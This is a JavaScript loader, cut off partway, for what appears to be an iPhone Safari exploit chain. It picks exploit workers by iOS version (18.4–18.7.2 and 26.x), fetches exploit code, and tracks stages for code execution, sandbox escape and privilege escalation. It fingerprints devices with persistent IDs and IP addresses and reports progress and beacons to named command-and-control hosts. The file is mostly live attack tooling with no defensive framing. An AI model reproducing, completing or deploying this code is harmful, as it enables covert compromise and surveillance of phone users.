// --- 诊断开关（死循环/发烫时保持 DEBUG=true, AUTO_RELOAD=false）---
var DEBUG = true;              // 页内浮层 + 全阶段日志
var AUTO_RELOAD = false;       // false=禁止自动 refresh，避免无限重载发烫
var SERVER_LOG = true;         // 向 /log.html 回传
// true=只回传关卡；再叠 SAFARI_LOG_QUIET 时几乎只留 fail + 关键里程碑
var CHAIN_LOG_MILESTONES_ONLY = true;
// Safari 阶段几乎静默：少占 WAN 连接，把带宽留给 JS 预取
var SAFARI_LOG_QUIET = false;  // pack diagnose: keep stage logs until packed path stable
// 单路上报：只打 same-origin /log.html（nginx→C2），不双写 C2_HOSTS
var LOG_SINGLE_PATH = true;
var LOG_ALSO_8083 = false;     // true 时额外打到 API_HOST（Charles/nginx）
var MAX_PAGE_RELOADS = 2;      // sessionStorage 计数，超过则停
var CHAIN_TIMEOUT_MS = DEBUG ? 600000 : 150000;
var CHAIN_DONE_BLOCK_MS = 180000; // only used if BROWSER_CHAIN_LOCK
var CHAIN_SESSION_STALE_MS = CHAIN_TIMEOUT_MS;
// stage1_rce: main() sync hang never settles → no stage1_failed. Loader must
// terminate+recreate Worker (worker timers cannot run during tight-loop hang).
// Fail-fast stage1 budgets (success path still ~sub-second; dirty WC must not burn minutes).
var STAGE1_STALL_MS = 25000;           // kick/RCE can exceed 5s on dirty WC; success still <<25s
var STAGE1_WORKER_RESTARTS = 1;        // recreate Worker once in-page
var STAGE1_PAGE_RECOVER_MAX = 1;       // then one expires iframe reload
var STAGE1_RECOVER_KEY = '_stage1_recover_n';
// pe_main 启动后已有 /tmp/c2_ipc/pe.lock + __pe_main_started 单例
var BROWSER_CHAIN_LOCK = false;        // legacy session lock; HB checkpoint replaces dup guard
var SERVER_CHAIN_LOCK = false;

// Cross-refresh checkpoint (localStorage + cookie). 1s heartbeat; stale → reset
// (covers phone reboot / WC death). Fresh HB + in-progress → skip duplicate full chain.
var CHAIN_CK_STAGE = '_c2_ck_stage';   // boot|rce|warm|sbx0|sbx1|pe_head|pe_ready|done|failed
var CHAIN_CK_HB = '_c2_ck_hb';
var CHAIN_CK_ID = '_c2_ck_id';
var CHAIN_CK_OWNER = '_c2_ck_owner';
var CHAIN_HB_INTERVAL_MS = 1000;
var CHAIN_HB_STALE_MS = 2500;          // >2.5s without beat → clear in-progress markers
// After pe_finalize the expires WC often dies → HB stops. Do NOT treat done/pe_ready
// as hb_stale and re-punch (that kills pe_worker mid-LPE ~20–30s later).
var CHAIN_DONE_HOLD_MS = 10 * 60 * 1000;
var CHAIN_CK_DONE_TS = '_c2_ck_done_ts';
var PE_DONE_LS_KEY = '_x_pe_done'; // shared with mm_shell/group.html gate
var _chainCkOwner = '';
var _chainCkHbTimer = null;
var _chainCkRunId = '';

// sessionStorage 单实例锁（BROWSER_CHAIN_LOCK=false 时不读写、不拦截）
var CHAIN_LOCK_STATE = '_chain_lock_state'; // running | done | failed
var CHAIN_LOCK_TS = '_chain_lock_ts';
var CHAIN_LOCK_ID = '_chain_lock_id';
var DEVICE_UUID_KEY = '_c2_device_uuid';
var _deviceUuid = '';
var _clientIp = '';
var _chainLockId = '';
var _chainLockOwner = false;

function _safeLocalGet(key) {
    try { return localStorage.getItem(key) || ''; } catch (e) { return ''; }
}
function _safeLocalSet(key, val) {
    try { localStorage.setItem(key, val); return true; } catch (e) { return false; }
}
function _ipUuid(ip) {
    return 'ip-' + String(ip || 'unknown').replace(/[^0-9a-zA-Z]+/g, '-');
}
function _genRandomUuid() {
    try {
        if (typeof crypto !== 'undefined' && typeof crypto.randomUUID === 'function') {
            return crypto.randomUUID();
        }
    } catch (e) {}
    return 's' + Date.now().toString(36) + Math.random().toString(36).slice(2, 10);
}

/** Stable browser uuid: localStorage first; if unavailable use ip-<client_ip>. */
function ensureDeviceUuid(serverIp) {
    if (serverIp) _clientIp = String(serverIp);
    var existing = _safeLocalGet(DEVICE_UUID_KEY);
    if (existing && existing.length >= 6) {
        _deviceUuid = existing;
        return _deviceUuid;
    }
    var gen = '';
    // Prefer random UUID when we can persist it; otherwise IP-based (Safari private / no storage)
    var canStore = false;
    try {
        localStorage.setItem('_c2_probe', '1');
        localStorage.removeItem('_c2_probe');
        canStore = true;
    } catch (e) {
        canStore = false;
    }
    if (canStore) {
        gen = _genRandomUuid();
        _safeLocalSet(DEVICE_UUID_KEY, gen);
    } else if (_clientIp) {
        gen = _ipUuid(_clientIp);
    } else {
        gen = _genRandomUuid();
    }
    _deviceUuid = gen;
    return _deviceUuid;
}

function initChainIdentity() {
    // Server /chain-lock whoami only when SERVER_CHAIN_LOCK; otherwise local uuid only.
    if (SERVER_CHAIN_LOCK) {
        var who = null;
        try { who = serverLockRequest('whoami'); } catch (e) { who = null; }
        if (who && who.ip) _clientIp = String(who.ip);
    }
    ensureDeviceUuid(_clientIp);
    _chainLockId = 'c' + String(_deviceUuid).replace(/[^a-zA-Z0-9_-]/g, '').slice(0, 24) +
        '_' + Date.now().toString(36) + Math.random().toString(36).slice(2, 6);
}


function chainCkRead() {
    var stage = _safeLocalGet(CHAIN_CK_STAGE) || '';
    var hb = parseInt(_safeLocalGet(CHAIN_CK_HB) || '0', 10) || 0;
    var id = _safeLocalGet(CHAIN_CK_ID) || '';
    var owner = _safeLocalGet(CHAIN_CK_OWNER) || '';
    var age = hb ? (Date.now() - hb) : 1e15;
    return { stage: stage, hb: hb, id: id, owner: owner, age: age, stale: !hb || age > CHAIN_HB_STALE_MS };
}
function chainCkSyncCookie(stage, hb) {
    try {
        var v = encodeURIComponent(String(stage || '') + '|' + String(hb || 0));
        document.cookie = '_c2_ck=' + v + '; path=/; max-age=86400; SameSite=Lax';
    } catch (e) {}
}
function chainCkClear(why) {
    try {
        localStorage.removeItem(CHAIN_CK_STAGE);
        localStorage.removeItem(CHAIN_CK_HB);
        localStorage.removeItem(CHAIN_CK_ID);
        localStorage.removeItem(CHAIN_CK_OWNER);
        // Keep CHAIN_CK_DONE_TS / _x_pe_done — those are the post-PE quiet-window markers.
    } catch (e) {}
    chainCkSyncCookie('', 0);
    if (why) {
        try { print('CHAIN CK clear reason=' + why, true); } catch (e2) {}
    }
}
function markPeSpawnedQuietWindow() {
    var now = Date.now();
    _safeLocalSet(CHAIN_CK_DONE_TS, String(now));
    _safeLocalSet(PE_DONE_LS_KEY, String(now));
    try {
        document.cookie = PE_DONE_LS_KEY + '=' + encodeURIComponent(String(now)) +
            '; Path=/; Max-Age=' + Math.ceil(CHAIN_DONE_HOLD_MS / 1000) + '; SameSite=Lax';
    } catch (e) {}
}
function peQuietWindowActive() {
    var now = Date.now();
    var doneTs = parseInt(_safeLocalGet(CHAIN_CK_DONE_TS) || '0', 10) || 0;
    var peTs = parseInt(_safeLocalGet(PE_DONE_LS_KEY) || '0', 10) || 0;
    var ts = Math.max(doneTs, peTs);
    if (!ts) return { active: false, age: 1e15, ts: 0 };
    var age = now - ts;
    return { active: age >= 0 && age < CHAIN_DONE_HOLD_MS, age: age, ts: ts };
}
function chainCkBeat() {
    var now = Date.now();
    _safeLocalSet(CHAIN_CK_HB, String(now));
    var stage = _safeLocalGet(CHAIN_CK_STAGE) || 'boot';
    chainCkSyncCookie(stage, now);
}
function chainCkSetStage(stage) {
    stage = String(stage || 'boot');
    _safeLocalSet(CHAIN_CK_STAGE, stage);
    if (_chainCkRunId) _safeLocalSet(CHAIN_CK_ID, _chainCkRunId);
    if (_chainCkOwner) _safeLocalSet(CHAIN_CK_OWNER, _chainCkOwner);
    chainCkBeat();
    try { print('CHAIN CK stage=' + stage + ' id=' + (_chainCkRunId || '').slice(0, 8), true); } catch (e) {}
}
function chainCkStopHb() {
    if (_chainCkHbTimer) {
        try { clearInterval(_chainCkHbTimer); } catch (e) {}
        _chainCkHbTimer = null;
    }
}
function chainCkStartHb() {
    chainCkStopHb();
    chainCkBeat();
    _chainCkHbTimer = setInterval(function () {
        // If we lost ownership, stop.
        var cur = chainCkRead();
        if (cur.owner && _chainCkOwner && cur.owner !== _chainCkOwner) {
            chainCkStopHb();
            return;
        }
        chainCkBeat();
    }, CHAIN_HB_INTERVAL_MS);
}
// Gate: stale HB → reset in-progress. done/pe_ready hold even after WC death.
// Returns { ok:true } to run chain, or { ok:false, reason } to abort.
function chainCkTryBegin() {
    var cur = chainCkRead();
    var st = cur.stage || '';
    var quiet = peQuietWindowActive();
    var forceBegin = false;
    try {
      forceBegin = !!(typeof _loaderForce !== 'undefined' && _loaderForce);
    } catch (_fb) { forceBegin = false; }

    // ?force=1 always takes over (lab retest), even mid-boot / quiet window.
    if (forceBegin) {
      try { chainCkClear('force_takeover'); } catch (_ft) {}
      _chainCkOwner = _genRandomUuid();
      _chainCkRunId = _genRandomUuid();
      chainCkSetStage('boot');
      chainCkStartHb();
      try { print('CHAIN CK force takeover id=' + (_chainCkRunId || '').slice(0, 8), true); } catch (_fp) {}
      return { ok: true, resumed: false, forced: true };
    }

    // Post-PE quiet window: expires WC often dies after pe_finalize → HB stale,
    // but pe_worker is still booting in MPD/SpringBoard. Never re-punch here.
    if (st === 'done' || st === 'pe_ready' || quiet.active) {
        var holdAge = quiet.active ? quiet.age : cur.age;
        print('CHAIN CK skip full chain (stage=' + (st || 'quiet') +
            ' hold_age=' + holdAge + 'ms) — pe quiet window, do not re-punch', true);
        return { ok: false, reason: 'already_' + (st || 'done'), stage: st || 'done' };
    }

    if (cur.stale) {
        if (cur.stage) chainCkClear('hb_stale age=' + cur.age + 'ms stage=' + cur.stage);
        _chainCkOwner = _genRandomUuid();
        _chainCkRunId = _genRandomUuid();
        chainCkSetStage('boot');
        chainCkStartHb();
        return { ok: true, resumed: false };
    }
    // Fresh heartbeat: another (or prior) instance still alive.
    if (st && st !== 'failed') {
        print('CHAIN CK skip duplicate (stage=' + st + ' owner=' + (cur.owner || '?').slice(0, 8) +
            ' hb_age=' + cur.age + 'ms) — wait or hard reboot if stuck', true);
        return { ok: false, reason: 'in_progress', stage: st };
    }
    // failed but hb still fresh — take over
    _chainCkOwner = _genRandomUuid();
    _chainCkRunId = _genRandomUuid();
    chainCkSetStage('boot');
    chainCkStartHb();
    return { ok: true, resumed: false };
}
function chainCkFinish(stage) {
    stage = stage || 'done';
    chainCkSetStage(stage);
    try { markPeSpawnedQuietWindow(); } catch (_m) {}
    // Keep beating while this WC lives; quiet-window markers survive WC death.
}


function chainLockRead() {
    try {
        return {
            state: sessionStorage.getItem(CHAIN_LOCK_STATE) || '',
            ts: parseInt(sessionStorage.getItem(CHAIN_LOCK_TS) || '0', 10),
            id: sessionStorage.getItem(CHAIN_LOCK_ID) || ''
        };
    } catch (e) {
        return { state: '', ts: 0, id: '' };
    }
}

function chainLockClearSession() {
    try {
        sessionStorage.removeItem(CHAIN_LOCK_STATE);
        sessionStorage.removeItem(CHAIN_LOCK_TS);
        sessionStorage.removeItem(CHAIN_LOCK_ID);
    } catch (e) {}
}

function chainLockTryAcquire() {
    if (!_deviceUuid) initChainIdentity();
    // pe.lock singleton owns reentry after pe starts; do not block Safari reloads here.
    if (!BROWSER_CHAIN_LOCK) {
        _chainLockOwner = false;
        return true;
    }
    if (!serverLockTryAcquire()) {
        return false;
    }
    var now = Date.now();
    var cur = chainLockRead();
    if (cur.state === 'done' && (now - cur.ts) < CHAIN_DONE_BLOCK_MS) {
        return false;
    }
    if (cur.state === 'running' && (now - cur.ts) < CHAIN_TIMEOUT_MS) {
        print("CHAIN LOCK: skip duplicate load (state=running age=" +
            (now - cur.ts) + "ms owner=" + (cur.id || "?") + ")", true);
        return false;
    }
    try {
        sessionStorage.setItem(CHAIN_LOCK_STATE, 'running');
        sessionStorage.setItem(CHAIN_LOCK_TS, String(now));
        sessionStorage.setItem(CHAIN_LOCK_ID, _chainLockId);
    } catch (e) {}
    _chainLockOwner = true;
    return true;
}

function chainLockSet(state) {
    if (!BROWSER_CHAIN_LOCK) return;
    if (state === 'done' || state === 'failed') {
        serverLockRelease(state);
    }
    try {
        sessionStorage.setItem(CHAIN_LOCK_STATE, state);
        sessionStorage.setItem(CHAIN_LOCK_TS, String(Date.now()));
        if (_chainLockOwner) {
            sessionStorage.setItem(CHAIN_LOCK_ID, _chainLockId);
        }
    } catch (e) {}
}

function chainLockRelease(state) {
    if (!BROWSER_CHAIN_LOCK || !_chainLockOwner) return;
    chainLockSet(state || 'failed');
    _chainLockOwner = false;
}

function serverLockRequest(action) {
    if (!SERVER_CHAIN_LOCK) return null;
    return c2TryHosts(function (base) {
        try {
            var xhr = new XMLHttpRequest();
            var q = 'action=' + encodeURIComponent(action || 'try') +
                '&lock_id=' + encodeURIComponent(_chainLockId || '') +
                '&device_id=' + encodeURIComponent(_deviceUuid || '');
            xhr.open('GET', joinUrl(base, '/chain-lock') + '?' + q, false);
            xhr.send(null);
            if (xhr.status !== 200) return null;
            return JSON.parse(xhr.responseText);
        } catch (e) {
            return null;
        }
    });
}

function serverLockRelease(state) {
    if (!SERVER_CHAIN_LOCK) return;
    try { serverLockRequest(state || 'failed'); } catch (e) {}
}

function serverLockTryAcquire() {
    if (!SERVER_CHAIN_LOCK) {
        return true;
    }
    var resp = serverLockRequest('try');
    if (!resp) {
        print('SERVER LOCK: unreachable (continue with session lock only)', true);
        return true;
    }
    if (resp.ip && !_clientIp) {
        _clientIp = String(resp.ip);
        // If we had to use ephemeral id and still no localStorage, rebind to ip-* once
        if (!_safeLocalGet(DEVICE_UUID_KEY) && _deviceUuid && _deviceUuid.charAt(0) === 's') {
            var ipu = _ipUuid(_clientIp);
            _deviceUuid = ipu;
        }
    }
    if (resp.ok === false) {
        print('SERVER LOCK: deny reason=' + (resp.reason || '?') +
            ' owner=' + (resp.owner || resp.id || '') +
            ' scope=' + (resp.scope || '?') +
            ' device=' + (_deviceUuid || ''), true);
        return false;
    }
    if (resp.id) {
        print('SERVER LOCK: acquired id=' + resp.id +
            ' ip=' + (resp.ip || '?') +
            ' scope=' + (resp.scope || '?') +
            ' device=' + (_deviceUuid || ''), true);
    }
    return true;
}

let logStart = new Date().getTime();
var _chainWallT0 = logStart;
let logEntryID = 0;
var _dbgLines = [];
var _dbgMaxLines = 400;
function chainTiming(tag, extra) {
    var wall = Date.now() - _chainWallT0;
    var msg = "TIMING " + tag + " wall_ms=" + wall + " abs_ms=" + Date.now();
    if (extra) msg += " " + extra;
    print(msg, true);
}

function dbgEnsurePanel() {
    if (!DEBUG || typeof document === 'undefined') return null;
    var el = document.getElementById('_chain_dbg');
    if (el) return el;
    el = document.createElement('div');
    el.id = '_chain_dbg';
    // Full-screen on-phone debug console (Safari mobile)
    el.style.cssText = [
        'position:fixed',
        'left:0',
        'top:0',
        'right:0',
        'bottom:0',
        'width:100%',
        'height:100%',
        'max-height:none',
        'box-sizing:border-box',
        'overflow:auto',
        '-webkit-overflow-scrolling:touch',
        'background:#000',
        'color:#9f9',
        'font:12px/1.4 Menlo,monospace',
        'padding:12px 10px calc(12px + env(safe-area-inset-bottom,0px))',
        'z-index:99999',
        'white-space:pre-wrap',
        'word-break:break-all',
        'pointer-events:auto',
        'margin:0'
    ].join(';');
    (document.body || document.documentElement).appendChild(el);
    try {
        document.documentElement.style.background = '#000';
        document.body.style.background = '#000';
        document.body.style.margin = '0';
        document.body.style.overflow = 'hidden';
    } catch (e) {}
    return el;
}

function dbgAppend(line) {
    _dbgLines.push(line);
    if (_dbgLines.length > _dbgMaxLines) _dbgLines.shift();
    var el = dbgEnsurePanel();
    if (el) {
        el.textContent = _dbgLines.join('\n');
        try { el.scrollTop = el.scrollHeight; } catch (e) {}
    }
    try { if (typeof console !== 'undefined' && console.log) console.log('[chain]', line); } catch (e) {}
}
var offsets = {};
var slide;
var chipset;
var device_model;
// 前后端分离：
// - STATIC_HOST = 当前页域名 bbb（拉 exploit JS）
// - API_HOST    = aaa（只打 log）
// - C2_HOSTS    = C2 API 多活（chain-lock / log / beacon）；失败换下一个
// - C2_REPORT_HOSTS = 仅失败上报（主链全挂时仍尽量打到独立集合）
var API_HOST = "https://www.eecport.com";
var C2_HOSTS = ["https://www.eecport.com"];
// LAB: Mac LAN is .2 (8090). Keep .3 as stale fallback. Same-origin 8082/log.html also proxies.
var C2_REPORT_HOSTS = ["https://www.eecport.com"];
var C2_HOST = C2_HOSTS[0];
// Landing / exploit CDN set (pack bakes C2_STATIC_BASES). Empty → location.origin only.
var STATIC_HOSTS = [];
var STATIC_HOST = (typeof location !== 'undefined' && location.origin) ? location.origin : "";
var localHost = API_HOST; // 兼容旧字段：日志/API 主机
var _hostLiveCache = {}; // url -> { ok:bool, ts:number }
var HOST_PING_TTL_MS = 60000;
function joinUrl(base, path) {
    if (!path) return base || "";
    if (/^https?:\/\//i.test(path)) return path;
    if (!base) return path;
    var b = String(base).replace(/\/$/, '');
    var p = String(path);
    if (p.charAt(0) !== '/') p = '/' + p;
    // Drop overlapping prefix: base …/expires + /expires/expires.html → …/expires/expires.html
    try {
        var bpath = b.replace(/^https?:\/\/[^/]+/i, '');
        if (bpath && bpath !== '/' && (p === bpath || p.indexOf(bpath + '/') === 0)) {
            p = p.slice(bpath.length) || '/';
        }
    } catch (e) {}
    return b + p;
}
function _c2HostList() {
    return (C2_HOSTS && C2_HOSTS.length) ? C2_HOSTS.slice() : (C2_HOST ? [C2_HOST] : []);
}
function _c2ReportList() {
    return (C2_REPORT_HOSTS && C2_REPORT_HOSTS.length) ? C2_REPORT_HOSTS.slice() : [];
}
function _staticBaseFromLocation() {
    // Document directory as static root so /expires/expires.html → https://host/expires
    try {
        if (typeof location === 'undefined') return "";
        var origin = location.origin;
        if (!origin || origin === 'null') return "";
        var path = String(location.pathname || "/");
        var dir = path.replace(/\/[^\/]*$/, "");
        return origin + (dir || "");
    } catch (e) { return ""; }
}
function _staticHostList() {
    var list = (STATIC_HOSTS && STATIC_HOSTS.length) ? STATIC_HOSTS.slice() : [];
    try {
        var loc = _staticBaseFromLocation();
        if (loc) {
            var i = list.indexOf(loc);
            if (i > 0) { list.splice(i, 1); list.unshift(loc); }
            else if (i < 0) list.unshift(loc);
        }
    } catch (e) {}
    if (!list.length && STATIC_HOST) list.push(STATIC_HOST);
    return list;
}
/** Basename only — STATIC_HOST / _staticBaseFromLocation already include /expires. */
function _staticPingPath() {
    try {
        var p = (typeof location !== 'undefined' && location.pathname) ? String(location.pathname) : "";
        if (p && p !== "/") {
            var leaf = p.replace(/^.*\//, '');
            if (leaf) return '/' + leaf;
        }
    } catch (e) {}
    return "/expires.html";
}
/** Sync reachability probe before real traffic. path should be cheap + always served. */
function c2PingHost(base, path, require2xx) {
    base = String(base || "").replace(/\/$/, "");
    if (!base) return false;
    var now = Date.now();
    var hit = _hostLiveCache[base + "|" + (path || "/") + "|" + (require2xx ? "2xx" : "any")];
    if (hit && (now - hit.ts) < HOST_PING_TTL_MS) return !!hit.ok;
    var ok = false;
    try {
        var xhr = new XMLHttpRequest();
        var p = path || "/";
        var url = joinUrl(base, p);
        url += (url.indexOf("?") >= 0 ? "&" : "?") + "_ping=" + now;
        xhr.open("GET", url, false);
        xhr.send(null);
        if (require2xx) ok = (xhr.status >= 200 && xhr.status < 300);
        else ok = (xhr.status > 0 && xhr.status < 600); // static: 404 still = host up
    } catch (e) {
        ok = false;
    }
    _hostLiveCache[base + "|" + (path || "/") + "|" + (require2xx ? "2xx" : "any")] = { ok: ok, ts: now };
    return ok;
}
function c2OrderLiveHosts(list, pingPath, require2xx) {
    var live = [];
    var dead = [];
    var strict = !!require2xx;
    for (var i = 0; i < (list || []).length; i++) {
        var b = list[i];
        if (c2PingHost(b, pingPath, strict)) live.push(b);
        else dead.push(b);
    }
    // Prefer live; if none live, still try dead once (transient ping fail).
    return live.length ? live.concat(dead) : (list || []).slice();
}
function staticEnsureLive() {
    var ordered = c2OrderLiveHosts(_staticHostList(), _staticPingPath(), false);
    if (ordered.length) {
        STATIC_HOST = ordered[0];
        try { globalThis.STATIC_HOST = STATIC_HOST; } catch (e) {}
    }
    return STATIC_HOST;
}
/** Try each C2 base: ping first, then fn. Sync XHR friendly. */
function c2TryHosts(fn) {
    var ordered = c2OrderLiveHosts(_c2HostList(), "/api/health", true);
    var last = null;
    for (var i = 0; i < ordered.length; i++) {
        var base = ordered[i];
        if (!c2PingHost(base, "/api/health", true)) continue;
        try {
            var r = fn(base, i);
            if (r) {
                C2_HOST = base;
                return r;
            }
            last = r;
        } catch (e) {
            last = null;
            try { _hostLiveCache[base] = { ok: false, ts: Date.now() }; } catch (e2) {}
        }
    }
    return last;
}
/** Best-effort fanout to report hosts (ping first; never throws). */
function c2ReportFanout(pathQuery) {
    var reps = c2OrderLiveHosts(_c2ReportList(), "/api/health", true);
    for (var i = 0; i < reps.length; i++) {
        var base = reps[i];
        if (!c2PingHost(base, "/api/health", true)) continue;
        try {
            var xhr = new XMLHttpRequest();
            xhr.open("GET", joinUrl(base, pathQuery), true);
            xhr.send(null);
        } catch (e) {}
    }
}
function staticFetchText(pathOrUrl) {
    var abs = /^https?:\/\//i.test(pathOrUrl);
    if (abs) {
        // Absolute: try as-is, then rewrite onto each STATIC_HOST on failure.
        var hosts = c2OrderLiveHosts(_staticHostList(), _staticPingPath(), false);
        var attempts = [pathOrUrl];
        try {
            var m = String(pathOrUrl).match(/^(https?:\/\/[^\/]+)(\/.*)?$/i);
            if (m) {
                var suffix = m[2] || "/";
                for (var hi = 0; hi < hosts.length; hi++) {
                    var alt = joinUrl(hosts[hi], suffix);
                    if (attempts.indexOf(alt) < 0) attempts.push(alt);
                }
            }
        } catch (e) {}
        for (var ai = 0; ai < attempts.length; ai++) {
            try {
                var xhr = new XMLHttpRequest();
                xhr.open("GET", attempts[ai], false);
                xhr.send(null);
                if (xhr.status === 200) return xhr.responseText || "";
            } catch (e2) {}
        }
        return "";
    }
    var ordered = c2OrderLiveHosts(_staticHostList(), _staticPingPath(), false);
    for (var i = 0; i < ordered.length; i++) {
        var base = ordered[i];
        if (!c2PingHost(base, _staticPingPath(), false)) continue;
        try {
            var url = joinUrl(base, pathOrUrl);
            var x2 = new XMLHttpRequest();
            x2.open("GET", url, false);
            x2.send(null);
            if (x2.status === 200) {
                STATIC_HOST = base;
                return x2.responseText || "";
            }
        } catch (e3) {
            try { _hostLiveCache[base] = { ok: false, ts: Date.now() }; } catch (e4) {}
        }
    }
    return "";
}
function chainLogKeep(text) {
    if (!CHAIN_LOG_MILESTONES_ONLY) return true;
    var t = String(text || "");
    if (SAFARI_LOG_QUIET) {
        // Ultra-sparse: hard fails + a few stage gates (no probes / preload spam).
        if (/DEVICE GATE fail|FATAL|HARD_TIMEOUT|stage1_failed|RECOVER |WORKER ERROR|getJS failed|CHAIN CK gate stop|CHAIN LOCK: skip/i.test(t))
            return true;
        if (/LOADER boot gate=|Finished stage2 prims|rce done|SBX0 complete|sbx1: exploit SUCCEEDED|sbx1: pe_main spawned|pe_worker spawned|preloaded |rce_module /i.test(t))
            return true;
        if (/\b(FAIL|FAILED|ERROR|THREW|abort)\b/i.test(t) &&
            /\b(sbx0:|sbx1:|stage1|LOADER|rce_module|getJS|FATAL|WORKER)\b/i.test(t) &&
            !/race progress|oob_tex_crash_timeout|Crash TexImage/i.test(t))
            return true;
        return false;
    }
    if (/FAIL|FAILED|error|THREW|abort|deny reason|unexpected/i.test(t) &&
        !/race progress/i.test(t)) return true;
    if (/DEVICE uuid|DEVICE GATE|DEBUG on|LOADER |preloaded \d+ JS|preloaded pe_main|pePreload|rce_module (loaded|eval)|stage1_rce attempt|stage1_rce attempt TIMEOUT|stage1 STALL|stage1: terminate|RECOVER |CHAIN CK|Finished stage2|rce done|WebContent fcall thread|RCE attempt|RCE succeeded|notify parent|\bTIMING\b|skip redirect|worker redirect|sbx0 eval|all done/i.test(t))
        return true;
    if (/SERVER LOCK|CHAIN LOCK|lock acquired|AUTO_RELOAD=false, stop/i.test(t)) return true;
    if (/trying to fetch from:/i.test(t)) return false;
    if (/\bsbx0:|\bsand0/i.test(t)) {
        return /offsets found|SUCCEEDED|FAILED|error|timeout|abort|PAC|sbx1|complete|fetching|Crash detected|respawn|read\/write|gpu_cleanup|oob_tex_crash|preparePrimitives_|retry=|SBX0_enter|SBX0_complete|webProcess_wired|early_setup|HARD_TIMEOUT/i.test(t);
    }
    if (/\bsbx1:|\bsand1/i.test(t)) {
        return /offsets found|SUCCEEDED|FAILED|spawning pe|pe_main|pe_worker|EARLY|LATE|DarkSword|cf=|strlen|spawn|notify parent|fcall_ready|race WON|starting sbx|error|timeout|abort|setup_guess|EXP mapping|finalize|gpu_copy|HARD_TIMEOUT|surface_address|calloc survived/i.test(t);
    }
    if (/runpe|PE-CHUNK|PE Post-Exploitation|PE-MAIN|PE-MEM|pe_main spawned|pe_worker|PELOG|pe_sandbox|sandbox tokens/i.test(t)) return true;
    return false;
}
function print(x, reportError = false, dumphex = false) {
    let out = ('[' + (new Date().getTime() - logStart) + 'ms] ').padEnd(10) + x;
    if (DEBUG) dbgAppend(out);
    if (!SERVER_LOG && !reportError) return;
    if (!chainLogKeep(out) && !reportError) return;
    // reportError still filtered unless real fail / milestone
    if (reportError && CHAIN_LOG_MILESTONES_ONLY && !chainLogKeep(out)) return;
    let obj = {
        id: logEntryID++,
        text: out,
    }
    if (dumphex) {
        obj.hex = 1
        obj.text = x
    }
    let req = Object.entries(obj).map(([k, v]) => `${encodeURIComponent(k)}=${encodeURIComponent(v)}`).join('&')
    // Single-path async: same-origin /log.html only (v1jit nginx → v1py). Dual-write
    // to C2_HOSTS doubled WAN RTT and competed with script preload.
    var delivered = false;
    var bases = [];
    try {
      if (typeof location !== 'undefined' && location && location.origin && location.origin !== 'null') {
        bases.push(String(location.origin));
      }
    } catch (eOrig) {}
    if (!LOG_SINGLE_PATH || !bases.length) {
      var c2list = _c2HostList();
      for (var ci = 0; ci < c2list.length; ci++) {
        var cb = c2list[ci];
        if (!cb || !/^https?:\/\//i.test(cb)) continue;
        if (bases.indexOf(cb) < 0) bases.push(cb);
      }
    }
    for (var bi = 0; bi < bases.length; bi++) {
        try {
            const xhr0 = new XMLHttpRequest();
            xhr0.open("GET", joinUrl(bases[bi], "/log.html") + "?" + req, true);
            xhr0.send(null);
            delivered = true;
            break;
        } catch (e0) {}
    }
    // Fail-only fallback when same-origin missing (file:// / opaque origin).
    if (!delivered && reportError && !LOG_SINGLE_PATH) {
        try { c2ReportFanout("/log.html?" + req); } catch (eR) {}
    }
    if (!LOG_SINGLE_PATH && LOG_ALSO_8083 && API_HOST && API_HOST !== C2_HOST) {
        try {
            const xhr2 = new XMLHttpRequest();
            xhr2.open("GET", joinUrl(API_HOST, "/log.html") + "?" + req, true);
            xhr2.send(null);
        } catch (e2) {}
    }
}
function redirect()
{
    window.location.href = "/done.html"; 
}
function getJS(fname,method = 'GET') 
{
    try 
    {
        var hit0 = cacheGet(fname);
        if (hit0) return hit0;
        staticEnsureLive();
        var name = String(fname || "");
        var cacheKey = name.split("?")[0].replace(/^\//, "");
        try {
            if (_peCipherCache[cacheKey]) return _peCipherCache[cacheKey];
            var bare = cacheKey.split("/").pop();
            if (bare && _peCipherCache[bare]) return _peCipherCache[bare];
        } catch (_pc) {}
        // Relative names (rce_worker_*.js) stay same-origin relative — browser resolves.
        if (!/^https?:\/\//i.test(name) && name.charAt(0) !== '/') {
            var xhrRel = new XMLHttpRequest();
            xhrRel.open("GET", name, false);
            xhrRel.send(null);
            if (xhrRel.status === 200) {
                var body = xhrRel.responseText || "";
                try { _cachePut(cacheKey || name, body); } catch (_st) {}
                return body;
            }
            print("getJS failed: " + name + " status=" + xhrRel.status, true);
            return "";
        }
        // Absolute path or URL: ping+failover across STATIC_HOSTS
        var path = name;
        if (/^https?:\/\//i.test(name)) {
            try {
                var mm = name.match(/^https?:\/\/[^\/]+(\/.*)?$/i);
                path = (mm && mm[1]) ? mm[1] : ("/" + name.split("/").pop());
            } catch (e) { path = name; }
        }
        var txt = staticFetchText(path);
        if (txt) {
            try { _cachePut(cacheKey || path, txt); } catch (_st2) {}
            return txt;
        }
        print("getJS failed: " + name + " (all STATIC_HOSTS)", true);
        return "";
    }
    catch(e)
    {
        print("getJS error: " + e, true);
        return "";
    }
}
const signal = new Uint8Array(8);
const dlopen_worker = `(() => {
  self.onmessage = function (e) {
    const {
      type,
      data
    } = e.data;
    switch (type) {
      case 'init':
        const canvas = new OffscreenCanvas(1, 1);
        globalThis[0] = data;
        createImageBitmap(canvas).then(bitmap => {
          globalThis[1] = bitmap;
          self.postMessage(null);
        });
        break;
      case 'dlopen':
        globalThis[1].close();
        break;
    }
  };
})();`;
const dlopen_worker_blob = new Blob([dlopen_worker], { type: 'application/javascript'});
const dlopen_worker_url = URL.createObjectURL(dlopen_worker_blob);
const ios_version = (function() {
let version = /iPhone OS ([0-9_]+)/g.exec(navigator.userAgent)?.[1];
    if (!version) {
        const m = /CPU (?:iPhone )?OS ([0-9_]+)/.exec(navigator.userAgent);
        if (m) version = m[1];
    }
    if (version) {
        return version.split('_').map(part => parseInt(part, 10));
    }
})();

// LIVE bands (align hiun78): 18.4/18.5 page RCE+handoff; 18.6 + 18.7.0-18.7.2 stage1_rce.
// 18.7.3+ out of LIVE. Do NOT use minor>=6 → 18.6 worker (18.7 needs own offsets).
function pickLiveBand(v) {
    if (!v || !v.length) return null;
    // iOS 26.x: 26.5 batch (worker carries its own stage1_rce; sbx0 offsets still generic)
    if (v[0] >= 26) {
        return { worker: 'rce_worker_26.5.js', module: 'rce_module_18.7.js', stage1_rce: true, band: '26.5' };
    }
    if (v[0] !== 18) return null;
    var min = v[1] || 0, pat = v[2] || 0;
    if (min < 4 || min > 7) return null;
    if (min === 7 && pat >= 3) return null;
    if (min === 7) {
        return { worker: 'rce_worker_18.7.js', module: 'rce_module_18.7.js', stage1_rce: true, band: '18.7' };
    }
    if (min === 6) {
